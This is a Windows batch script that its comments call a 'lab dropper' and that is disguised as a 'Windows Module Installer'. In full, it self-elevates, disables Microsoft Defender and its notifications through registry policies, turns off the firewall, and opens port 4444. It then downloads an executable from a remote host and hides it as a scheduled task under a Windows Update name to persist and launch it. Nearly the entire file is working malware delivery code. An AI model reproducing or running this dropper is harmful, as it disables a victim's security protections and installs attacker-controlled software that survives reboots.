@echo off
setlocal EnableDelayedExpansion
title Windows Module Installer

:: ================================================================
:: LAB DROPPER FIX
:: Order: Defender OFF -> Firewall OFF -> Download -> Persist -> Launch
:: No early exit before Defender disable.
:: No lock file. No watchdog. No WMI. Single schtask onlogon.
:: Pre-req: Tamper Protection must be OFF (manual, one-time)
:: ================================================================

set "BASE=%ProgramData%\Microsoft\Windows\WER\Temp"
set "LOG=%BASE%\dropper.log"
set "PAYLOAD=%BASE%\svc.exe"
set "TASKNAME=\Microsoft\Windows\WindowsUpdate\AU"
set "URL=http://192.168.56.101:8000/lab_payload.exe"

if not exist "%BASE%" mkdir "%BASE%" 2>nul
echo === DROPPER FIX %DATE% %TIME% === > "%LOG%"

:: ---------- 0. SELF-ELEVATE ----------
net session >nul 2>&1
if %errorLevel% neq 0 (
    powershell -NoProfile -WindowStyle Hidden -Command "Start-Process '%~f0' -Verb RunAs -WindowStyle Hidden"
    exit /b
)
echo [+] Admin >> "%LOG%"

:: ---------- 1. DEFENDER DISABLE (ALWAYS RUNS) ----------
echo [*] Disabling Defender... >> "%LOG%"

powershell -NoProfile -WindowStyle Hidden -Command ^
 "Set-MpPreference -DisableRealtimeMonitoring $true -DisableBehaviorMonitoring $true -DisableIOAVProtection $true -DisableScriptScanning $true -DisableArchiveScanning $true -DisableEmailScanning $true -DisableRemovableDriveScanning $true -DisableBlockAtFirstSeen $true -MAPSReporting Disabled -SubmitSamplesConsent NeverSend -EA SilentlyContinue" >> "%LOG%" 2>&1

:: Policy override (so Defender cannot self-heal back)
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender" /v "DisableAntiSpyware" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v "DisableRealtimeMonitoring" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v "DisableBehaviorMonitoring" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v "DisableOnAccessProtection" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v "DisableScanOnRealtimeEnable" /t REG_DWORD /d 1 /f >nul 2>&1
gpupdate /force >nul 2>&1

:: Verify RT actually off — wait up to 10s
set "RT=UNKNOWN"
for /L %%i in (1,1,5) do (
    for /f "tokens=*" %%R in ('powershell -NoProfile -Command "if((Get-MpComputerStatus).RealTimeProtectionEnabled){'ON'}else{'OFF'}"') do set "RT=%%R"
    if "!RT!"=="OFF" goto :defender_ready
    timeout /t 2 /nobreak >nul
)
:defender_ready
echo [+] RealTimeProtection after disable: !RT! >> "%LOG%"

if "!RT!"=="ON" (
    echo [X] Defender still ON - Tamper Protection likely ON. >> "%LOG%"
    echo [X] Manually toggle Tamper Protection OFF in Windows Security, then re-run. >> "%LOG%"
    exit /b 1
)

:: ---------- 2. SILENCE NOTIFICATIONS ----------
reg add "HKLM\Software\Policies\Microsoft\Windows Defender\UX Configuration" /v "Notification_Suppress" /t REG_DWORD /d 1 /f >nul 2>&1
reg add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender Security Center\Systray" /v "HideSystray" /t REG_DWORD /d 1 /f >nul 2>&1
powershell -NoProfile -WindowStyle Hidden -Command "Stop-Service WpnService -Force -EA SilentlyContinue" >nul 2>&1
echo [+] Notifications silenced >> "%LOG%"

:: ---------- 3. FIREWALL ----------
netsh advfirewall set allprofiles state off >nul 2>&1
netsh advfirewall firewall add rule name="L_4444" dir=in action=allow protocol=TCP localport=4444 >nul 2>&1
echo [+] Firewall off >> "%LOG%"

:: ---------- 4. DOWNLOAD PAYLOAD ----------
if exist "%PAYLOAD%" del /f /q "%PAYLOAD%" >nul 2>&1
set "DL=0"
for /L %%i in (1,1,5) do (
    if "!DL!"=="0" (
        powershell -NoProfile -WindowStyle Hidden -Command "try{(New-Object Net.WebClient).DownloadFile('%URL%','%PAYLOAD%')}catch{}" >nul 2>&1
        if exist "%PAYLOAD%" for %%A in ("%PAYLOAD%") do if %%~zA GTR 10000 set "DL=1"
        if "!DL!"=="0" (
            curl.exe -s -o "%PAYLOAD%" "%URL%" >nul 2>&1
            if exist "%PAYLOAD%" for %%A in ("%PAYLOAD%") do if %%~zA GTR 10000 set "DL=1"
        )
        if "!DL!"=="0" timeout /t 3 >nul
    )
)
if "!DL!"=="0" (
    echo [X] Download failed >> "%LOG%"
    exit /b 1
)
for %%A in ("%PAYLOAD%") do echo [+] Payload: %%~zA bytes >> "%LOG%"

:: ---------- 5. PERSISTENCE (single, onlogon) ----------
schtasks /delete /tn "%TASKNAME%" /f >nul 2>&1
schtasks /create /tn "%TASKNAME%" /tr "\"%PAYLOAD%\"" /sc onlogon /rl HIGHEST /f >nul 2>&1
if %errorLevel% equ 0 (echo [+] Schtask created >> "%LOG%") else (echo [!] Schtask failed >> "%LOG%")

:: ---------- 6. LAUNCH (only if not running) ----------
tasklist /fi "imagename eq svc.exe" 2>nul | find /i "svc.exe" >nul
if %errorLevel% neq 0 (
    pushd "%BASE%"
    start "" /b "%PAYLOAD%"
    popd
    echo [+] Payload launched >> "%LOG%"
) else (
    echo [i] svc.exe already running >> "%LOG%"
)

:: ---------- 7. FINAL VERIFY ----------
timeout /t 3 /nobreak >nul
tasklist /fi "imagename eq svc.exe" 2>nul | find /i "svc.exe" >nul
if %errorLevel%==0 (echo [+] VERIFY: svc.exe alive >> "%LOG%") else (echo [X] VERIFY: svc.exe died - Defender killed it >> "%LOG%")
netstat -an | findstr 4444 >> "%LOG%" 2>&1

echo [+] Complete >> "%LOG%"
exit /b 0